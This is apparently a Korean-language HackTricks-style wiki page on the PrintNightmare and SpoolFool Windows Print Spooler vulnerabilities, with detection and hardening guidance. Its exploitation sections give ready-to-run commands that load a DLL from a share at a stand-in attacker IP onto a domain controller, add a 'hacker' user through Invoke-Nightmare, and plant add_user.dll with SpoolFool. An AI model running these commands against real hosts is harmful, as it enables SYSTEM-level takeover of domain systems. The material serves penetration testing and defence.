# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (Windows 인쇄 스풀러 원격 코드 실행(RCE)/권한 상승(LPE))

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare는 Windows **인쇄 스풀러** 서비스의 취약점들을 통칭하는 이름으로, **SYSTEM 권한으로 임의의 코드를 실행**할 수 있으며 스풀러에 RPC로 연결할 수 있는 경우에는 도메인 컨트롤러와 파일 서버에서 **원격 코드 실행(RCE)** 이 가능합니다. 가장 많이 악용된 CVE는 **CVE-2021-1675** (처음에는 LPE로 분류됨)와 **CVE-2021-34527** (완전한 RCE)입니다. **CVE-2021-34481(“Point & Print”)** 및 **CVE-2022-21999(“SpoolFool”)** 과 같은 후속 취약점은 공격 표면이 여전히 완전히 차단되지 않았음을 보여 줍니다.

**드라이버 기반 RCE/LPE**보다 스풀러를 통한 **인증 강제 / 릴레이**를 알아보려는 경우, [프린터 인증 강제 악용에 관한 다른 페이지](printers-spooler-service-abuse.md)를 확인하세요. 이 페이지는 **드라이버 / DLL을 SYSTEM 권한으로 로드하는 방법**에 중점을 둡니다.

별도의 **폼 열거 힙 오버플로**와 관리자 권한 및 `SeDebugPrivilege`가 필요한 프로세스 내부 도달 가능성 제한은 [호출자가 선언한 출력 길이와 뒤에서부터 채워지는 문자열](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings)을 참조하세요.<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. 취약한 구성 요소 및 CVE

| 연도 | CVE | 약칭 | 기본 취약점 유형 | 참고 |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|“프린트나이트메어 #1”|LPE|2021년 6월 CU에서 패치되었으나 CVE-2021-34527로 우회됨|
|2021|CVE-2021-34527|“프린트나이트메어”|RCE/LPE|인증된 사용자는 `AddPrinterDriverEx`를 통해 원격 공유에서 드라이버 DLL을 로드할 수 있습니다. 2021년 8월 이후에는 보통 Point & Print 정책을 약화해야 합니다.|
|2021|CVE-2021-34481|“포인트 앤 프린트”|LPE|관리자가 아닌 사용자가 서명되지 않은 드라이버를 설치할 수 있음|
|2022|CVE-2022-21999|“스풀풀”|LPE|임의 디렉터리 생성 → DLL 심기 – 2021년 패치 이후에도 작동|

모두 **MS-RPRN / MS-PAR RPC 메서드** 중 하나(`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`)를 악용하거나 **Point & Print** 내부의 신뢰 관계를 이용합니다.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. 익스플로잇 기법

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 도메인 컨트롤러 원격 침해(CVE-2021-34527)

인증된 **비특권** 도메인 사용자는 다음과 같은 방법으로 원격 스풀러(흔히 DC)에서 임의의 DLL을 **NT AUTHORITY\SYSTEM** 로 실행할 수 있습니다.

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

널리 사용되는 PoC에는 **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#), 그리고 **mimikatz**의 Benjamin Delpy가 만든 `misc::printnightmare / lsa::addsid` 모듈이 있습니다.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 로컬 권한 상승(지원되는 모든 Windows 버전, 2021~2024년)

동일한 API를 **로컬에서** 호출해 `C:\Windows\System32\spool\drivers\x64\3\`에서 드라이버를 로드하면 SYSTEM 권한을 얻을 수 있습니다.

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 패치된 호스트의 최신 트리아지

완전히 업데이트된 호스트에서는 Windows가 기본적으로 프린터 드라이버 설치를 **관리자만 가능하도록** 설정했기 때문에 공개된 PrintNightmare PoC가 실패하는 경우가 많습니다(`RestrictDriverInstallationToAdministrators=1`, 2021년 8월 10일부터 적용). 대상에 익스플로잇을 시도하기 전에 먼저 레거시 프린터 배포를 위해 환경에서 해당 보안 변경을 되돌렸는지 확인하세요.<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

가장 주목할 만한 취약 설정값은 보통 다음 두 가지입니다.<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Linux에서 PoC를 실행하기 전에 대상이 관련 인쇄 RPC 인터페이스를 노출하는지 빠르게 확인하세요.

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

일부 최신 공개 도구는 DLL을 전송하기 전에 더 안전한 **확인/목록 조회** 절차도 제공합니다.

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> 권한이 낮은 사용자로 `RPC_E_ACCESS_DENIED`(`0x8001011b`)가 반환된다면, 대개 전송 오류가 아니라 2021년 이후의 기본 설정이 적용된 것입니다.

> Windows 11 22H2 이상 및 이후 클라이언트 빌드에서는 원격 인쇄가 기본적으로 **TCP를 통한 RPC**를 사용하며, **명명된 파이프를 통한 RPC** (`\PIPE\spoolss`)는 명시적으로 다시 활성화하지 않는 한 비활성화됩니다. 일부 구형 PoC와 실습 환경 문서는 여전히 명명된 파이프에 접근할 수 있다고 가정합니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 “패치된” 네트워크에서의 Package Point & Print 악용

많은 기업 환경은 헬프데스크나 인쇄 서버의 작업 흐름상 비관리자 사용자에게 드라이버 설치/업데이트를 허용해야 했기 때문에, 2021년 최초 패치 이후에도 **정책상 취약한 상태**로 남았습니다. 실제 공격 절차는 다음과 같습니다.

- 보안 프롬프트가 완전히 비활성화되어 있다면, **기존 방식의 임의 DLL PrintNightmare**가 여전히 가장 빠른 경로입니다.
- `Only use Package Point and Print`이 활성화되어 있다면, 일반 DLL을 그대로 심는 대신 대개 **서명된 패키지 인식 드라이버** 경로로 전환해야 합니다.<sup>[[3]](#references)</sup>
- 2024년 연구에 따르면 **`Package Point and Print - Approved servers`만으로는 확고한 신뢰 경계가 되지 않습니다**. 공격자가 승인된 인쇄 서버 하나의 이름 확인을 스푸핑하거나 하이재킹할 수 있다면, 피해자를 정책 검사를 통과하는 악성 서버로 계속 유도할 수 있습니다.<sup>[[4]](#references)</sup>
- UNC 강화와 RPC-over-SMB 강제 설정을 함께 적용해도 불안정할 수 있습니다. 최신 클라이언트가 **TCP를 통한 RPC로 폴백**할 수 있기 때문입니다.<sup>[[4]](#references)</sup>

이 때문에 최신 PrintNightmare 유형의 악용은 2021년 PoC를 그대로 재현하는 것보다 **엔터프라이즈 프린터 배포 정책을 악용하는 것**에 가까운 경우가 많습니다.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – 2021년 수정 사항 우회

Microsoft의 2021년 패치는 원격 드라이버 로드를 차단했지만 **디렉터리 권한을 강화하지는 않았습니다**. SpoolFool은 `SpoolDirectory` 매개변수를 악용해 `C:\Windows\System32\spool\drivers\` 아래에 임의의 디렉터리를 만들고, 페이로드 DLL을 넣은 다음 스풀러가 이를 로드하도록 합니다:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> 이 익스플로잇은 2022년 2월 업데이트 전까지 최신 패치가 모두 적용된 Windows 7 → Windows 11 및 Server 2012R2 → 2022에서 작동합니다<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. 탐지 및 헌팅

* **PrintService 로그** – *Microsoft-Windows-PrintService/Operational* 채널을 활성화하고, 성공 및 실패 시도 모두에서 **이벤트 ID 316** (드라이버 추가/업데이트, 일반적으로 DLL 이름 포함)를 모니터링합니다. 의심스러운 스풀러 모듈/드라이버 로드 실패를 나타내는 **이벤트 ID 808/811**과 함께 확인하세요.
* **Sysmon** – 부모 프로세스가 **spoolsv.exe**일 때 `C:\Windows\System32\spool\drivers\*` 내부에서 발생하는 `Event ID 7`(이미지 로드) 또는 `11/23`(파일 쓰기/삭제)를 확인합니다.
* **프로세스 계보** – **spoolsv.exe**가 `cmd.exe`, `rundll32.exe`, PowerShell 또는 예상치 못한 서명되지 않은 자식 프로세스를 실행할 때마다 경고를 발생시킵니다.
* **네트워크 텔레메트리** – `spoolsv.exe`에서 공격자가 제어하는 공유로 향하는 예상치 못한 SMB 가져오기나, 인쇄 서버로 작동해서는 안 되는 서버에서 발생하는 비정상적인 프린터 RPC 트래픽은 모두 강력한 단서입니다.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. 완화 및 보안 강화

1. **패치!** – Print Spooler 서비스가 설치된 모든 Windows 호스트에 최신 누적 업데이트를 적용합니다.
2. **필요하지 않은 곳에서는 스풀러를 비활성화**합니다. 특히 도메인 컨트롤러에서 비활성화하세요:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **원격 연결을 차단**하면서 로컬 인쇄는 허용합니다 – 그룹 정책: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Point & Print를 관리자만 사용할 수 있도록 유지**하려면 다음을 설정합니다:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   자세한 지침은 Microsoft KB5005652를 참조하세요<sup>[[1]](#references)</sup>
5. 비즈니스 요구 사항으로 `RestrictDriverInstallationToAdministrators=0`을 설정해야 한다면, 다른 모든 프린터 정책은 **부분적인 완화 조치일 뿐**이라고 간주하세요. 최소한 **패키지 인식 드라이버**를 우선 사용하고, **패키지 Point and Print만 사용**을 활성화하며, **패키지 Point and Print - 승인된 서버**를 포리스트 내의 명시된 인쇄 서버로 제한하세요.<sup>[[3]](#references)</sup>
6. 프린터 매핑 문제를 해결하기 위해 **프린터 RPC 개인정보 보호 설정을 되돌리지 마세요** . `RpcAuthnLevelPrivacyEnabled=0`으로 설정한 환경은 **CVE-2021-1678** 대응을 위해 추가된 보안 강화를 되돌리는 것이므로, 일반적으로 보안 점검 중 추가로 면밀히 살펴볼 필요가 있습니다.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. 관련 연구 및 도구

* [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules) 모듈
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – `-check`, `-list`, `-delete` 모드를 지원하는 표준 Impacket 구현
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – SMB 기본 전송, 다중 대상 지원, `MS-RPRN` 및 `MS-PAR` 모드를 모두 갖춘 래퍼
* SharpPrintNightmare(C#) / Invoke-Nightmare(PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – 패키지 Point & Print를 통해 취약한 프린터 드라이버를 직접 가져와 악용
* SpoolFool 익스플로잇 및 분석 글
* SpoolFool 및 기타 스풀러 버그용 0patch 마이크로패치

드라이버를 로드하는 대신 스풀러를 통해 **인증을 강제하려면** [프린터 스풀러 서비스 악용](printers-spooler-service-abuse.md)으로 이동하세요.

---

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft – KB5005652: 새로운 Point & Print 기본 드라이버 설치 동작 관리](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – 스풀풀: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – 2024년 PrintNightmare 실용 가이드](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare는 아직 끝나지 않았다](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - 역공학 활용 ER 11 (전체 연구 PDF)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
